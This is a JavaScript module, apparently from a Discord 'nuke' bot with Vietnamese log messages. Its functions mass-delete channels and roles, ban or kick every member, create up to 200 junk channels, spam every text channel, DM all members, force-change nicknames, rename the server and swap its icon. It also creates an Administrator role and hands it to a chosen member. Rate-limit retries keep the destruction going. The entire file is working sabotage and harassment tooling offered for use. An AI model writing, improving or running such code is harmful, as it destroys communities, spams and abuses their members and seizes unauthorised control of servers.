'use strict';

const { ChannelType, PermissionsBitField } = require('discord.js');
const { createLimiter, isRateLimit, sleep } = require('./limiter');

function randTag() {
  return Math.random().toString(36).slice(2, 5).padEnd(3, 'x');
}

async function withRetry(fn, run, tries) {
  const max = tries || 3;
  let lastErr = null;
  for (let i = 0; i < max; i += 1) {
    try {
      return await fn();
    } catch (err) {
      lastErr = err;
      if (isRateLimit(err)) {
        run.limited();
        await sleep(1200 + i * 800);
        continue;
      }
      throw err;
    }
  }
  throw lastErr;
}

async function deleteAllChannels(guild, run, options) {
  const opts = options || {};
  const keep = new Set(opts.keep || []);
  const limit = createLimiter(opts.concurrency || 3);
  const targets = [...guild.channels.cache.values()].filter((c) => c.deletable && !keep.has(c.id));

  await Promise.all(
    targets.map((channel) =>
      limit(async () => {
        try {
          await withRetry(() => channel.delete('[nuke]'), run);
          run.add('kenh da xoa');
        } catch (err) {
          run.miss('xoa kenh loi');
        }
      })
    )
  );

  return targets.length;
}

async function deleteAllRoles(guild, run, options) {
  const opts = options || {};
  const keep = new Set(opts.keep || []);
  const limit = createLimiter(opts.concurrency || 3);
  const targets = [...guild.roles.cache.values()].filter(
    (role) => role.id !== guild.id && !role.managed && role.editable && !keep.has(role.id)
  );

  await Promise.all(
    targets.map((role) =>
      limit(async () => {
        try {
          await withRetry(() => role.delete('[nuke]'), run);
          run.add('role da xoa');
        } catch (err) {
          run.miss('xoa role loi');
        }
      })
    )
  );

  return targets.length;
}

async function massAction(guild, run, mode, options) {
  const opts = options || {};
  const skip = new Set(opts.skip || []);
  const limit = createLimiter(opts.concurrency || 3);
  const members = await guild.members.fetch({ force: true });
  const me = guild.members.me;

  const targets = [...members.values()].filter((member) => {
    if (member.user.bot) return false;
    if (member.id === guild.ownerId) return false;
    if (skip.has(member.id)) return false;
    if (me && member.id === me.id) return false;
    return mode === 'ban' ? member.bannable : member.kickable;
  });

  await Promise.all(
    targets.map((member) =>
      limit(async () => {
        try {
          if (mode === 'ban') {
            await withRetry(() => member.ban({ reason: '[nuke]' }), run);
            run.add('ban');
          } else {
            await withRetry(() => member.kick('[nuke]'), run);
            run.add('kick');
          }
        } catch (err) {
          run.miss(`${mode} loi`);
        }
      })
    )
  );

  return targets.length;
}

async function spawnChannels(guild, run, count, baseName, concurrency) {
  const total = Math.max(1, Math.min(200, count || 1));
  const name = (baseName || 'nuked').slice(0, 60);
  const limit = createLimiter(concurrency || 3);

  await Promise.all(
    Array.from({ length: total }, (_, i) =>
      limit(async () => {
        try {
          await withRetry(
            () =>
              guild.channels.create({
                name: `${name}-${i}-${randTag()}`.slice(0, 100),
                type: ChannelType.GuildText,
                reason: '[nuke]',
              }),
            run
          );
          run.add('kenh da tao');
        } catch (err) {
          run.miss('tao kenh loi');
        }
      })
    )
  );
}

async function spamAll(guild, run, rounds, content, concurrency) {
  const text = String(content || 'nuked').slice(0, 2000);
  const loops = Math.max(1, Math.min(100, rounds || 1));
  const me = guild.members.me;
  const limit = createLimiter(concurrency || 3);

  const channels = [...guild.channels.cache.values()].filter((channel) => {
    if (!channel.isTextBased || !channel.isTextBased()) return false;
    if (!me) return true;
    const perms = channel.permissionsFor(me);
    return Boolean(perms && perms.has(PermissionsBitField.Flags.SendMessages));
  });

  const tasks = [];
  for (const channel of channels) {
    for (let i = 0; i < loops; i += 1) {
      tasks.push(
        limit(async () => {
          try {
            await withRetry(() => channel.send(text), run);
            run.add('tin nhan da gui');
          } catch (err) {
            run.miss('gui tin loi');
          }
        })
      );
    }
  }

  await Promise.all(tasks);
  return { channels: channels.length, messages: tasks.length };
}

async function createAdminRole(guild, run, member) {
  const role = await withRetry(
    () =>
      guild.roles.create({
        name: 'admin',
        color: 0xff0000,
        permissions: [PermissionsBitField.Flags.Administrator],
        reason: '[nuke]',
      }),
    run
  );
  run.add('role admin da tao');

  if (member) {
    await withRetry(() => member.roles.add(role), run);
    run.add('gan role admin');
  }
  return role;
}

async function nickAll(guild, run, nickname, concurrency) {
  const name = String(nickname || 'nuked').slice(0, 32);
  const limit = createLimiter(concurrency || 3);
  const members = await guild.members.fetch({ force: true });
  const me = guild.members.me;

  const targets = [...members.values()].filter(
    (member) => !member.user.bot && member.manageable && (!me || member.id !== me.id)
  );

  await Promise.all(
    targets.map((member) =>
      limit(async () => {
        try {
          await withRetry(() => member.setNickname(name, '[nuke]'), run);
          run.add('nick da doi');
        } catch (err) {
          run.miss('doi nick loi');
        }
      })
    )
  );

  return targets.length;
}

async function dmAll(guild, run, content, concurrency) {
  const text = String(content || 'nuked').slice(0, 2000);
  const limit = createLimiter(concurrency || 3);
  const members = await guild.members.fetch({ force: true });

  const targets = [...members.values()].filter((member) => !member.user.bot);

  await Promise.all(
    targets.map((member) =>
      limit(async () => {
        try {
          await withRetry(() => member.send(text), run);
          run.add('DM da gui');
        } catch (err) {
          run.miss('DM loi');
        }
      })
    )
  );

  return targets.length;
}

async function renameGuild(guild, run, name) {
  const clean = String(name || 'nuked').slice(0, 100);
  await withRetry(() => guild.setName(clean, '[nuke]'), run);
  run.add('doi ten server');
  return clean;
}

async function setIcon(guild, run, url) {
  const res = await fetch(url);
  if (!res.ok) throw new Error(`icon: HTTP ${res.status}`);
  const buffer = Buffer.from(await res.arrayBuffer());
  await withRetry(() => guild.setIcon(buffer, '[nuke]'), run);
  run.add('doi avatar server');
  return buffer.length;
}

module.exports = {
  deleteAllChannels,
  deleteAllRoles,
  massAction,
  spawnChannels,
  spamAll,
  createAdminRole,
  nickAll,
  dmAll,
  renameGuild,
  setIcon,
};
